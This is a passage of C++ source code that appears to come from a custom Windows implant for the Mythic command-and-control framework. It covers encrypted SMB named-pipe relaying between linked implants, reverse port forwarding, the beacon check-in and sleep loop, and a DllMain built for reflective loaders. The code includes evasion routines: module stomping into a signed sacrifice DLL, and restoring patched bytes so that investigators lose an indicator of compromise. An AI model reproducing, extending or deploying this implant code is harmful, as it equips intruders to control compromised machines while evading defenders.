                        DWORD msg_blob_len = ((DWORD)del_blob[dpos] << 24) | ((DWORD)del_blob[dpos+1] << 16) |
                                              ((DWORD)del_blob[dpos+2] << 8)  | del_blob[dpos+3];
                        dpos += 4;
                        if (dpos + msg_blob_len > del_blob_len) break;
                        const BYTE* msg_blob = del_blob + dpos;
                        dpos += msg_blob_len;

                        // Match the linked peer. BLUEPRINT BUG #4b (uuid
                        // adoption fallback): after the peer's delegate
                        // checkin Mythic reassigns its callback UUID, so an
                        // exact match against the handshake-time LinkedPeers
                        // entry may not exist. Fall back to the FIRST active
                        // peer and adopt the delegate's uuid as its identity.
                        int match_pi = -1;
                        int first_active = -1;
                        for (int pi = 0; pi < ES_MAX_LINKED_PEERS; pi++) {
                            if (!inst->LinkedPeers[pi].active) continue;
                            if (first_active < 0) first_active = pi;
                            DWORD pu_len = es_strlen(inst->LinkedPeers[pi].uuid);
                            if (pu_len != uuid_len) continue;
                            BOOL match = TRUE;
                            for (DWORD ci = 0; ci < pu_len; ci++) {
                                if (inst->LinkedPeers[pi].uuid[ci] != peer_uuid[ci]) { match = FALSE; break; }
                            }
                            if (match) { match_pi = pi; break; }
                        }
                        if (match_pi < 0 && first_active >= 0) {
                            match_pi = first_active;
                            DWORD cp = 0;
                            for (DWORD uc = 0; uc < uuid_len && cp < sizeof(inst->LinkedPeers[match_pi].uuid) - 1; uc++)
                                inst->LinkedPeers[match_pi].uuid[cp++] = (char)peer_uuid[uc];
                            inst->LinkedPeers[match_pi].uuid[cp] = 0;
                        }
                        if (match_pi < 0) continue;
                        int pi = match_pi;

                        // Forward: prepend DELEGATE_RELAY_MAGIC(0xFF), encrypt
                        // with OUR payload AES key (= the link session key the
                        // peer stored at handshake), send over the pipe.
                        DWORD relay_len = 1 + msg_blob_len;
                        BYTE* relay_buf = (BYTE*)es_malloc(inst, relay_len);
                        if (!relay_buf) continue;
                        relay_buf[0] = DELEGATE_RELAY_MAGIC;
                        if (msg_blob_len > 0)
                            es_memcpy(relay_buf + 1, (PVOID)msg_blob, msg_blob_len);

                        BYTE* enc_relay = NULL; DWORD enc_relay_len = 0;
                        BOOL sent_ok = FALSE;
                        if (mythic_encrypt(inst, relay_buf, relay_len, &enc_relay, &enc_relay_len) && enc_relay) {
                            sent_ok = smb_send_frame(inst, inst->LinkedPeers[pi].pipe, enc_relay, enc_relay_len);
                            es_free(inst, enc_relay);
                        }
                        es_free(inst, relay_buf);
                        if (!sent_ok) continue;

                        // Read the peer's reply (ALWAYS comes — the peer-side
                        // processor responds even on empty results) and strip
                        // the link-session-key layer.
                        BYTE* peer_resp = NULL; DWORD peer_resp_len = 0;
                        smb_recv_frame(inst, inst->LinkedPeers[pi].pipe, &peer_resp, &peer_resp_len);
                        if (!peer_resp || peer_resp_len == 0) {
                            if (peer_resp) es_free(inst, peer_resp);
                            continue;
                        }
                        BYTE* dec_resp = NULL; DWORD dec_resp_len = 0;
                        if (!mythic_decrypt(inst, peer_resp, peer_resp_len, &dec_resp, &dec_resp_len) || !dec_resp) {
                            es_free(inst, peer_resp);
                            continue;
                        }
                        es_free(inst, peer_resp);

                        // Track the peer's CURRENT uuid (TLV_UUID in its
                        // response): after the peer adopted its new callback
                        // uuid (bug #4a) its replies carry the new identity —
                        // update the peer table so future delegates match.
                        DWORD resp_uuid_len = 0;
                        BYTE* resp_uuid = tlv_find(dec_resp, dec_resp_len, TLV_TYPE_UUID, &resp_uuid_len);
                        if (resp_uuid && resp_uuid_len > 0 &&
                            resp_uuid_len < sizeof(inst->LinkedPeers[pi].uuid)) {
                            DWORD cp = 0;
                            for (DWORD uc = 0; uc < resp_uuid_len && cp < sizeof(inst->LinkedPeers[pi].uuid) - 1; uc++)
                                inst->LinkedPeers[pi].uuid[cp++] = (char)resp_uuid[uc];
                            inst->LinkedPeers[pi].uuid[cp] = 0;
                        }

                        // Queue ACTION_LINK_MSG response for the next
                        // get_tasking drain (same TLV_DELEGATES piggyback as
                        // LINK_ADD): action | len32+uuid | len32+msg_blob.
                        DWORD action_msg_len = 1 + 4 + uuid_len + 4 + dec_resp_len;
                        BYTE* action_msg = (BYTE*)es_malloc(inst, action_msg_len);
                        if (action_msg) {
                            DWORD ap = 0;
                            action_msg[ap++] = LINK_MSG;
                            pack_be32(action_msg + ap, uuid_len); ap += 4;
                            es_memcpy(action_msg + ap, (PVOID)peer_uuid, uuid_len); ap += uuid_len;
                            pack_be32(action_msg + ap, dec_resp_len); ap += 4;
                            es_memcpy(action_msg + ap, dec_resp, dec_resp_len); ap += dec_resp_len;
                            queue_pending_msg(inst, action_msg, ap);
                        }
                        es_free(inst, dec_resp);
                    }
                }
            }
#endif // SMB_TRANSPORT
        }

#ifdef INCLUDE_RPFWD
        // W-D2: downstream rportfwd relay data (Mythic-side onward
        // connections streaming back): [server_id][exit][len][data] entries
        if (tasks && tasks_len > 0) {
            DWORD rpf_down_len = 0;
            BYTE* rpf_down = tlv_find(tasks, tasks_len, TLV_TYPE_RPFWD, &rpf_down_len);
            if (rpf_down && rpf_down_len > 0)
                rpfwd_handle_downstream(inst, rpf_down, rpf_down_len);
        }
#endif

        if (tasks) es_free(inst, tasks);

        // W-D4: checkin - skip the sleep once and immediately re-poll
        if (inst->ForceCheckin) {
            inst->ForceCheckin = FALSE;
            continue;
        }

        // Alertable idle: SleepEx(interval + jitter, TRUE) — see core/sleep.cc.
        do_sleep(inst, inst->Config.sleep_ms);
    }
#endif // HTTP_TRANSPORT / AZURE_BLOB_TRANSPORT

#ifdef SMB_TRANSPORT
    // P1b SMB P2P path — blocking named-pipe serve loop (B1's src/transport/
    // smb.cc): link handshake + encrypted peer tasking via
    // es_smb_process_tasking, until inst->Running == FALSE.
    smb_server_loop(inst);
#endif

    if (inst->ExitFunc == 1) {
#ifdef INCLUDE_EVASION_MODULE_SHIFT
#ifdef _WIN64
        // P4-C module shifting: restore the sacrifice DLL's original
        // .text/.pdata bytes before the process dies, erasing the
        // Modified-Code IoC. One-shot guarded; no-op without a shift backup.
        module_shift_restore(inst);
#endif
#endif
        inst->Win32.ExitProcess(0);
    } else {
#ifdef INCLUDE_EVASION_MODULE_SHIFT
#ifdef _WIN64
        module_shift_restore(inst);
#endif
#endif
        // P4-C: route thread exit through the BeaconGate proxy when armed
        // (the gate's EXITTHREAD slot runs the sleepmask's exit chain).
        gate_ExitThread(inst, 0);
    }
}

// ─── DllMain — UDRL protocol: DLL_BEACON_USER_DATA (0x0D) →
// DLL_PROCESS_ATTACH (1) → DLL_BEACON_START (0x04, blocking agent_main) ───
static DWORD WINAPI _agent_thread(LPVOID param) {
    PINSTANCE inst = (PINSTANCE)param;
    // P4-C: module stomp arm point (x64, INCLUDE_EVASION_MODULE_STOMP).
    // Runs after agent_init (resolved APIs, parsed config). On success
    // module_stomp_init transfers execution to the copy of the agent that now
    // lives in a signed sacrifice DLL's .text and does NOT return; on failure
    // it returns FALSE and agent_main continues from the original image.
    // v2 note: Base.Length is the full mapped DLL SizeOfImage, so on builds
    // where no sacrifice .text can hold the image the size gate rejects the
    // stomp and the agent keeps running normally - the abort is safe.
#ifdef INCLUDE_EVASION_MODULE_STOMP
#ifdef _WIN64
    if (inst->Base.Length > 0 && !inst->ModuleStomp.bEntryPatched) {
        if (module_stomp_init(inst)) {
            // Execution was transferred; we should not reach here.
            return 0;
        }
        DBG(inst, "[ES] ModuleStomp: init failed, continuing from original image");
    }
#endif
#endif

    agent_main((PINSTANCE)param);
    return 0;
}

extern "C"
BOOL WINAPI DllMain(HINSTANCE hDll, DWORD dwReason, LPVOID lpReserved) {
    PINSTANCE inst = &g_Instance;
    if (!g_Initialized) {
        es_memset(inst, 0, sizeof(INSTANCE));
        g_Initialized = TRUE;
    }

    switch (dwReason) {
        case DLL_BEACON_USER_DATA:
            if (lpReserved) {
                es_memcpy(&inst->savedUserData, lpReserved, sizeof(USER_DATA));
                inst->pUserData = &inst->savedUserData;
                if (inst->pUserData->allocatedMemory) {
                    es_memcpy(&inst->BeaconInfo.allocatedMemory,
                              inst->pUserData->allocatedMemory,
                              sizeof(ALLOCATED_MEMORY));
                }
            }
            break;

        case DLL_PROCESS_ATTACH:
            agent_init(inst, hDll);
            // No pUserData => a plain LoadLibrary-style attach (not a UDRL):
            // run the agent on its own thread. UDRL loaders instead call us
            // back with DLL_BEACON_START and expect agent_main to block.
            if (!inst->pUserData) {
                inst->Win32.CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)_agent_thread, inst, 0, NULL);
            }
            break;

        case DLL_BEACON_START:
            DBG(inst, "[ES] DLL_BEACON_START");
            agent_main(inst);
            break;
    }
    return TRUE;
}

// ─── P1a trim decision list (v1 main.cc → v2 main.cc) ───
// KEPT: DllMain CS protocol; g_Instance/_get_instance/_es_reloc_anchor; CRT
//   intrinsic shims (memset/memcpy/___chkstk_ms); base64 pair (v1 ownership:
//   main.cc); DJB2 + PEB walk + resolve_function (incl. export forwarding);
//   resolve_apis (trimmed to k32/ntdll/advapi32/wininet/snapshot/pipe sets);
//   parse_config (v1 layout, http+smb tails); agent_init (v1-final Base-from-
//   PE-headers shape, SALT_RETAIN, BeaconInfo allocatedMemory preserve);
//   tlv_pack/tlv_size/pack_be32; wrap_with_uuid; build_checkin_msg;
//   build_get_tasking_msg (P1b: delegates drain implemented); build_response_msg;
//   send_mythic_msg envelope; agent_main loop (killdate, 6x5s checkin retry,
//   reconnect path, task triple iteration, delegate relay with uuid-adoption
//   fallback, alertable idle); es_smb_process_tasking (P1b peer-side
//   processor, uuid adoption on delegate checkin); _agent_thread.
// TRIMMED: guardrails_check call (was NOT #ifdef-gated at the call site in
//   v1 agent_main; guardrails.cc/evasion headers are not in the P1a tree —
//   deleted. pre_sleep_seconds is still parsed to keep the blob layout
//   byte-exact, and consumed again when guardrails lands in P2);
//   module_stomp/module_shift/callstack/hellshall/sleepmask/ekko (no headers,
//   builder-off in P1a); TRACE file-append util (common.h no-ops it — deleted
//   the calls); es_memcpy/es_memset/es_strlen/es_strcpy/es_strcmp/es_malloc/
//   es_realloc/es_free DEFINITIONS (moved to W1's core/utils.cc — main.cc now
//   calls them via common.h); es_smb_process_tasking + delegate relay block
//   (P1b); socks/rpfwd handling (P2); azure_blob transport (v2 drops it);
//   x86/__readfsdword branches (v2 is x64-only); main_entry (gone in v1-final).
